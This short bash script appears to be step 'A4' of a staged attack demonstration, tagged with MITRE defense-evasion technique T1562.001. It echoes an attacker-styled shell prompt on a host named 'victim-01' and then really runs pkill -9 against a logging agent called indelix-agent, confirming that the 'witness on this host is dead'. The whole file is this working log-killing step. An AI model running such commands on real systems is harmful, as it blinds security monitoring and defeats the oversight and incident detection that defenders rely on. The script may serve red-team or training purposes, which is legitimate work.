#!/bin/bash
# A4 — Kill the logging agent.   MITRE T1685 (T1562.001)
echo "[attacker@victim-01 ~]# pgrep -af indelix-agent"; pgrep -af indelix-agent
echo "[attacker@victim-01 ~]# pkill -9 -f indelix-agent"
pkill -9 -f indelix-agent
sleep 0.3
echo "[attacker@victim-01 ~]# pgrep -af indelix-agent"; pgrep -af indelix-agent || echo "(no process) — the witness on this host is dead."
